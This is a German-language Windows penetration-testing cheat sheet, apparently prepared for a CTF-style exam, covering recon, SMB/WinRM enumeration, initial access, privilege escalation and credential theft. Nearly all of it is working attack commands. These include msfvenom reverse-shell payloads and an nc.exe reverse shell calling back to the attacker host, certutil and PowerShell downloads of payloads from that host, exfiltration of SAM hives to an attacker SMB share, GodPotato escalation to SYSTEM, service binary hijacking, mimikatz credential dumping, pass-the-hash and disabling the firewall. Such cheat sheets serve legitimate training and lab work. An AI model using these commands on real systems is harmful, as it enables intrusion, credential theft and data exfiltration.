# WINDOWS – Pentesting Cheat Sheet

> **Ablauf:** Recon → Enum (SMB/Web/WinRM) → Initial Access → lokale Enum → PrivEsc → Flags.
> **Zwei-User-Prinzip:** keine User-Flag beim Initial Access → es gibt einen **zweiten User** (`C:\Users`).
> **Cracking/Wordlists/gobuster/john** → siehe **Teil 3 (Cracking & Enumeration)**.
> **SMB im Detail** → siehe **SMB_Initial_Access_Walkthrough.md**.

---

## 1. Recon

```bash
nmap -p- <IP>                                  # alle Ports
nmap -p 135,139,445 -sV -sC <IP>               # SMB gezielt (OS, Rechnername)
nmap -sCV -p <ports> <IP>                       # Version + Default-Skripte
```
**Windows-Ports:** 80/8080 HTTP(IIS) · 135/139/445 SMB · 3389 RDP · 5900 VNC · **5985 WinRM** · 47001 WinRM

---

## 2. Enumeration (extern)

### SMB (135/139/445) – kommt in der Prüfung vor
```bash
nmap -p 445 --script=smb-protocols,smb-security-mode,smb-enum-shares,smb-enum-users <IP>
smbmap -H <IP>                        # READ/WRITE-Rechte pro Share!
netexec smb <IP> --shares             # (oder crackmapexec/cme)
smbclient -L //<IP> -N                 # Shares anonym listen
smbclient //<IP>/<share> -N            # verbinden -> recurse ON; prompt OFF; mget *
nmap -p 445 --script=smb-vuln-ms17-010 <IP>    # EternalBlue (nur ALTE Systeme!)
```
> **SMBv1 fehlt in `smb-protocols` (Dialekte ab 2.x)? → EternalBlue fällt raus.** Bei Win10/11 normal.
> **Share READ/WRITE + Inhalt unter Web `/files/`? → Webshell hochladen (siehe §3).**

### Web / IIS (80/8080)
```bash
whatweb http://<IP>                    # Tech-Stack
curl -I http://<IP>                    # Header (Microsoft-IIS/10.0 = Windows!)
gobuster dir -u http://<IP> -w /usr/share/wordlists/dirb/common.txt -x aspx,asp,php,txt
```
**Checkliste:** Quelltext/Lore lesen · `/admin`, Login → **Default Creds?** · Anwendung+Version googeln · Upload-Formulare.

### WinRM (5985) / RDP (3389) / VNC (5900)
```bash
netexec winrm <IP> -u <user> -p <pass>          # Creds gültig? "Pwn3d!" = Admin
evil-winrm -i <IP> -u <user> -p <pass>          # Shell (schönster Weg)
evil-winrm -i <IP> -u <user> -H <NT-Hash>       # Pass-the-Hash
xfreerdp /u:<user> /p:<pass> /v:<IP>            # RDP
vncviewer <IP>:5900
```

---

## 3. Initial Access

### msfvenom – Windows-Payloads
```bash
# stageless (nc-kompatibel, ein "_"):  Listener = nc -lvnp 4444
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI> LPORT=4444 -f exe  -o s.exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI> LPORT=4444 -f aspx -o s.aspx  # IIS!
# staged (nc-INkompatibel, "/"):       Listener = msfconsole multi/handler
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<KALI> LPORT=4444 -f exe -o m.exe
# MSI (für AlwaysInstallElevated)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI> LPORT=4444 -f msi -o p.msi
```
> **IIS führt `.aspx`/`.asp` aus – NICHT `.php`.** Sprache/OS immer ans Ziel anpassen.

### Web-Upload → RCE
```
1. Upload-Formular ODER beschreibbarer SMB-Share der unter Web liegt
2. shell.aspx hochladen  (smbclient //<IP>/<share> -N -c 'put shell.aspx')
3. Listener starten:  nc -lvnp 4444
4. Im Browser aufrufen: http://<IP>/files/shell.aspx
```

### Reverse Shells (kurz = besser, wenig tippen)
```cmd
:: nc.exe vorher hochladen (liegt auf Kali unter /usr/share/windows-resources/binaries/nc.exe), dann:
nc.exe <KALI> 4444 -e cmd.exe
:: PowerShell-Oneliner -> Generator: revshells.com (in VM-Browser)
```

### File Transfer (mehrere Wege – falls einer blockiert ist)
```cmd
:: --- 1. HTTP / certutil (Standard, Kali: python3 -m http.server 80) ---
certutil -urlcache -f http://<KALI>/s.exe C:\Users\Public\s.exe   :: = Windows-wget
powershell -c "Invoke-WebRequest http://<KALI>/s.exe -OutFile s.exe"
powershell -c "(New-Object Net.WebClient).DownloadFile('http://<KALI>/s.exe','s.exe')"

:: --- 2. SMB (sehr sauber für Windows!) ---
:: Kali:  impacket-smbserver share . -smb2support        (Ordner als Share "share")
copy \\<KALI>\share\s.exe C:\Users\Public\s.exe          :: laden
copy C:\loot\sam.hive \\<KALI>\share\                    :: exfil (rausschieben!)
:: mit Auth (neuere Windows verlangen sie):
:: Kali:  impacket-smbserver share . -smb2support -user u -password p
net use \\<KALI>\share /user:u p

:: --- 3. FTP (nicht-interaktiv per Script-Datei, da CMD kein Login-Prompt mag) ---
:: Kali:  python3 -m pyftpdlib -p 21 -w
echo open <KALI> 21> ftp.txt & echo anonymous>> ftp.txt & echo x>> ftp.txt & echo binary>> ftp.txt & echo get s.exe>> ftp.txt & echo bye>> ftp.txt
ftp -s:ftp.txt

:: --- 4. PowerShell-Base64-Fallback (ohne Netz, copy/paste) ---
:: Kali:  base64 -w0 s.exe  -> String kopieren, dann:
powershell -c "[IO.File]::WriteAllBytes('s.exe',[Convert]::FromBase64String('<b64>'))"
```
> **`C:\Users\Public` = fast immer schreibbar** – dorthin laden.
> **Exfil (SAM/System-Hives, Loot RAUS):** am einfachsten via **SMB** (`copy ... \\<KALI>\share\`).

### Troubleshooting (Exploit läuft nicht)
- Python-Exploit? → *was schickt er?* → mit `curl` nachbauen · gibt's ein msf-Modul?
- GitHub-Exploit? → **precompiled binary** suchen (nicht selbst kompilieren)
- msf-Modul: **Target/RHOST auf Windows** setzen · Payload staged vs. stageless prüfen
- Detail: URL mit `/` am Ende – beide probieren

---

## 4. Lokale Enumeration (nach der Shell)

```cmd
whoami /priv                :: SeImpersonate? SeBackup? (PrivEsc-Vektor!)
whoami /all                 :: User + Gruppen + Privilegien
net user                    :: alle User -> ZWEITER USER? (C:\Users)
net localgroup administrators
systeminfo                  :: OS-Version, Patchstand
tasklist /v                 :: Prozesse mit User
schtasks /query /fo LIST /v | findstr "SYSTEM"   :: Tasks als SYSTEM
```
**Loot / Quick Wins:**
```cmd
cmdkey /list                :: gespeicherte Creds
type %APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
findstr /si password *.xml *.ini *.txt *.config
dir C:\Users\<user>\Desktop          :: Desktop! kein unnötiger Trash = jedes Icon = Hinweis
dir /s /b C:\Users\*.txt *.kdbx
```
**Netzwerk-Enum (zweiter Host / User / Pivot):**
```cmd
ipconfig /all
netstat -ano                :: aktive Verbindungen + Ports + PID
arp -a                      :: wer war zuletzt im Subnetz
route print ; nslookup <host>
```
**net-Befehle (Shares / Domain / AD):**
```cmd
net share                          :: Freigaben
net view /domain                   :: Rechner in der Domäne
net localgroup administrators      :: lokale Admins
net group "Domain Admins" /domain  :: Domain-Admins
net use \\<host>\c$ /user:<u> <p>  :: Share mit Creds mounten
```
**winPEAS** (automatisiert) zum Laufen kriegen.

---

## 5. Privilege Escalation

**Prüfreihenfolge:** 1. AlwaysInstallElevated 2. Dienst-ACLs 3. Scheduled Tasks (SYSTEM) 4. Unquoted Service Paths 5. gespeicherte Creds 6. Token-Impersonation

### SeImpersonatePrivilege → Potato → SYSTEM  ⭐ (häufigster Vektor!)
**Trigger:** `whoami /priv` → `SeImpersonatePrivilege Enabled` (typisch: `iis apppool\*`, `mssql`, `NETWORK SERVICE`).

| Exploit | Wann |
|---|---|
| **GodPotato** | **universell** (Server 2012 – Win 11) → erste Wahl, precompiled |
| **PrintSpoofer** | wenn Print-Spooler läuft |
| JuicyPotato/-NG | nur alt (< Win10 1809) |
| ~~HotPotato~~ | tot – nicht nehmen |

```bash
# 1. Kali: Binary bereitlegen + Server
python3 -m http.server 80
```
```cmd
:: 2. Ziel: laden nach C:\Users\Public
cd C:\Users\Public
certutil -urlcache -f http://<KALI>/GodPotato-NET4.exe gp.exe
:: 3. ERST verifizieren:
gp.exe -cmd "cmd /c whoami"            :: -> nt authority\system
:: 4. Flags direkt lesen (dir VOR type – Namen nie raten!):
gp.exe -cmd "cmd /c dir  C:\Users\<user>\Desktop"
gp.exe -cmd "cmd /c type C:\Users\<user>\Desktop\user.txt"
:: 4b. ODER SYSTEM-Reverse-Shell (nc.exe hochladen, Kali: nc -lvnp 4444):
gp.exe -cmd "cmd /c C:\Users\Public\nc.exe <KALI> 4444 -e cmd.exe"
```
```cmd
:: PrintSpoofer-Alternative:
PrintSpoofer64.exe -i -c cmd
```

### AlwaysInstallElevated
```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
:: beide =1 ? -> MSI (§3) bauen und:
msiexec /quiet /qn /i C:\Users\Public\p.msi
```

### Schwache Dienst-ACLs / Service-Binary tauschen
```cmd
accesschk.exe -uwcqv "Authenticated Users" *
accesschk.exe -uwcqv "Everyone" *
sc config <Dienst> binpath= "C:\Users\Public\s.exe"
sc stop <Dienst> & sc start <Dienst>
```

### Scheduled Task (SYSTEM)
```cmd
schtasks /query /fo LIST /v | findstr "SYSTEM"
:: editierbaren Task? -> ausgeführte .exe durch msfvenom-EXE ersetzen (umbenennen)
```

### AutoLogon-Klartextpasswort (schnell prüfen!)
```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
```

### Unquoted Service Path
```cmd
:: Dienste mit Pfad OHNE Anführungszeichen + Leerzeichen finden:
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows\\" | findstr /i ".exe" | findstr /v """
:: z.B. C:\Program Files\My Service\svc.exe -> lege C:\Program.exe (msfvenom) ab -> Dienst neu starten
```

---

## 6. Windows-Hashes & Pass-the-Hash

**Hash-Arten:** `NT-Hash` (PtH-fähig) · `NetNTLMv2` (nur lokal cracken, via `responder`).

```bash
# SAM/SYSTEM offline dumpen (sam.hive, system.hive gefunden/exfiltriert?)
reg save HKLM\SAM sam.hive & reg save HKLM\SYSTEM system.hive   :: auf dem Ziel (als Admin/SYSTEM)
impacket-secretsdump -sam sam.hive -system system.hive LOCAL    :: auf Kali
# Pass-the-Hash
evil-winrm -i <IP> -u Administrator -H <NT-Hash>
impacket-psexec -hashes :<NT-Hash> Administrator@<IP>
# NetNTLMv2 cracken -> Teil 3 (john/hashcat)
```
**mimikatz (auf dem Ziel, als Admin/SYSTEM – Hashes/Klartext live auslesen):**
```
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords      :: NT-Hashes + evtl. Klartext im Speicher
mimikatz # lsadump::sam                   :: lokale SAM-Hashes
mimikatz # sekurlsa::pth /user:Administrator /ntlm:<hash> /domain:.   :: PtH
```

---

## 7. LOLBins (nützlich)
```cmd
netsh wlan show profile <name> key=clear     :: WLAN-Passwort
netsh advfirewall set allprofiles state off  :: Firewall aus
wmic qfe get HotFixID,InstalledOn            :: Patchstand
```

## 8. Base64 (Windows)
```powershell
[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes("Text"))
[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("<b64>"))
```
```cmd
certutil -encode in.txt out.txt   ::  certutil -decode out.txt dec.txt
```

## 9. Proof / Abgabe
```cmd
whoami & ipconfig
type C:\Users\<user>\Desktop\user.txt
type C:\Users\Administrator\Desktop\root.txt
```
Doku pro Lücke: **Beschreibung → Risiko → Walkthrough**.
Bsp. Risiko: *Dienstkonto mit SeImpersonatePrivilege → Token-Impersonation → SYSTEM.*
